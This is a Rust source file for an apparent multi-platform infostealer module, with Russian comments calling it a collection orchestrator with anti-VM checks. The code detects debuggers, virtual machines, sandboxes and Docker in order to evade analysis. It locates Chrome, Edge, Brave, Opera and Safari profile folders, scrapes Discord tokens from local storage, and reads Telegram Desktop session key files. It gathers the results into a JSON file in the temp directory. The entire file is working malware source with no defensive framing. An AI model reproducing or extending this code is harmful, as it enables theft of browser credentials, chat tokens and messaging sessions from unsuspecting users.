// rust | src/extractor.rs | runtime: Win/macOS/Android | цель: оркестратор сбора + anti-vm
use std::thread;
use std::time::Duration;
use serde_json::{json, Value};

pub fn is_sandboxed() -> bool {
    // 1. Базовые проверки (отладчик, env, docker)
    #[cfg(windows)]
    {
        use windows_sys::Win32::System::Diagnostics::Debug::IsDebuggerPresent;
        if unsafe { IsDebuggerPresent() } != 0 {
            return true;
        }
    }
    for k in &["VBOX", "VMWARE", "VIRTUAL", "SANDBOX", "WINE", "XEN"] {
        if std::env::var_os(k).is_some() {
            return true;
        }
    }
    #[cfg(target_os = "macos")]
    {
        if let Ok(out) = std::process::Command::new("sysctl")
            .args(["-n", "hw.model"])
            .output()
        {
            let m = String::from_utf8_lossy(&out.stdout).to_lowercase();
            if m.contains("virtualbox") || m.contains("vmware") || m.contains("parallels") {
                return true;
            }
        }
    }
    #[cfg(unix)]
    {
        if let Ok(s) = std::fs::read_to_string("/proc/self/status") {
            for line in s.lines() {
                if line.starts_with("TracerPid:") {
                    if let Some(v) = line.split(':').nth(1) {
                        if v.trim().parse::<u32>().unwrap_or(0) != 0 {
                            return true;
                        }
                    }
                }
            }
        }
        if std::path::Path::new("/.dockerenv").exists() {
            return true;
        }
    }

    // 2. Продвинутые проверки VM (RAM, CPU, RDTSC, MAC, Disk, Registry)
    #[cfg(windows)]
    {
        if crate::anti_vm::is_vm() {
            return true;
        }
    }

    false
}

#[cfg(windows)]
fn browser_roots() -> Vec<(&'static str, std::path::PathBuf)> {
    let local = std::env::var("LOCALAPPDATA").unwrap_or_default();
    let appdata = std::env::var("APPDATA").unwrap_or_default();
    vec![
        ("chrome", std::path::PathBuf::from(&local).join("Google\\Chrome\\User Data")),
        ("edge", std::path::PathBuf::from(&local).join("Microsoft\\Edge\\User Data")),
        ("brave", std::path::PathBuf::from(&local).join("BraveSoftware\\Brave-Browser\\User Data")),
        ("opera", std::path::PathBuf::from(&appdata).join("Opera Software\\Opera Stable")),
    ]
}

#[cfg(target_os = "macos")]
fn browser_roots() -> Vec<(&'static str, std::path::PathBuf)> {
    let home = dirs::home_dir().unwrap_or_default();
    let lib = home.join("Library/Application Support");
    vec![
        ("chrome", lib.join("Google/Chrome")),
        ("edge", lib.join("Microsoft Edge")),
        ("brave", lib.join("BraveSoftware/Brave-Browser")),
        ("safari", lib.join("com.apple.Safari")),
    ]
}

#[cfg(any(target_os = "android", target_os = "linux"))]
fn browser_roots() -> Vec<(&'static str, std::path::PathBuf)> {
    let home = dirs::home_dir().unwrap_or_default();
    vec![
        ("chrome", home.join(".config/google-chrome")),
        ("firefox", home.join(".mozilla/firefox")),
    ]
}

fn harvest_discord() -> Vec<Value> {
    let mut out = Vec::new();
    #[cfg(windows)]
    {
        let appdata = std::env::var("APPDATA").unwrap_or_default();
        let base = std::path::PathBuf::from(&appdata).join("Discord");
        for loc in ["Local Storage/leveldb", "sessionStorage"] {
            let p = base.join(loc);
            if p.exists() {
                if let Ok(rd) = std::fs::read_dir(&p) {
                    for e in rd.flatten() {
                        if let Ok(data) = std::fs::read(e.path()) {
                            let text = String::from_utf8_lossy(&data);
                            for line in text.split('\0') {
                                if line.contains("token") && line.contains("discord") {
                                    out.push(json!({"source": loc, "raw": line.trim()}));
                                }
                            }
                        }
                    }
                }
            }
        }
    }
    #[cfg(target_os = "macos")]
    {
        let home = dirs::home_dir().unwrap_or_default();
        let base = home.join("Library/Application Support/discord");
        let ls = base.join("Local Storage/leveldb");
        if ls.exists() {
            if let Ok(rd) = std::fs::read_dir(&ls) {
                for e in rd.flatten() {
                    if let Ok(data) = std::fs::read(e.path()) {
                        let text = String::from_utf8_lossy(&data);
                        for line in text.split('\0') {
                            if line.contains("token") {
                                out.push(json!({"source": "mac", "raw": line.trim()}));
                            }
                        }
                    }
                }
            }
        }
    }
    out
}

#[cfg(windows)]
fn harvest_telegram() -> Vec<Value> {
    let mut out = Vec::new();
    let appdata = std::env::var("APPDATA").unwrap_or_default();
    let tg = std::path::PathBuf::from(&appdata).join("Telegram Desktop\\tdata");
    if tg.exists() {
        if let Ok(rd) = std::fs::read_dir(&tg) {
            for e in rd.flatten() {
                let p = e.path();
                let n = p.file_name().unwrap_or_default().to_string_lossy().to_string();
                if n == "key_data" || n.starts_with("d877f") || n.ends_with(".s") || n.ends_with(".d") {
                    if let Ok(data) = std::fs::read(&p) {
                        out.push(json!({
                            "file": n,
                            "size": data.len(),
                            "b64_head": base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &data[..data.len().min(256)])
                        }));
                    }
                }
            }
        }
    }
    out
}

#[cfg(not(windows))]
fn harvest_telegram() -> Vec<Value> {
    Vec::new()
}

pub fn gather_all() -> Value {
    thread::sleep(Duration::from_millis(1500));

    let mut browsers = Vec::new();
    for (tag, root) in browser_roots() {
        if root.exists() {
            if let Some(b) = crate::browser::harvest_browser(&root, tag) {
                browsers.push(b);
            }
        }
    }

    let result = json!({
        "system": crate::system::gather_system(),
        "browsers": browsers,
        "discord": harvest_discord(),
        "telegram": harvest_telegram()
    });

    let out_path = std::env::temp_dir().join("justice_data.json");
    let _ = std::fs::write(&out_path, serde_json::to_string_pretty(&result).unwrap_or_default());

    result
}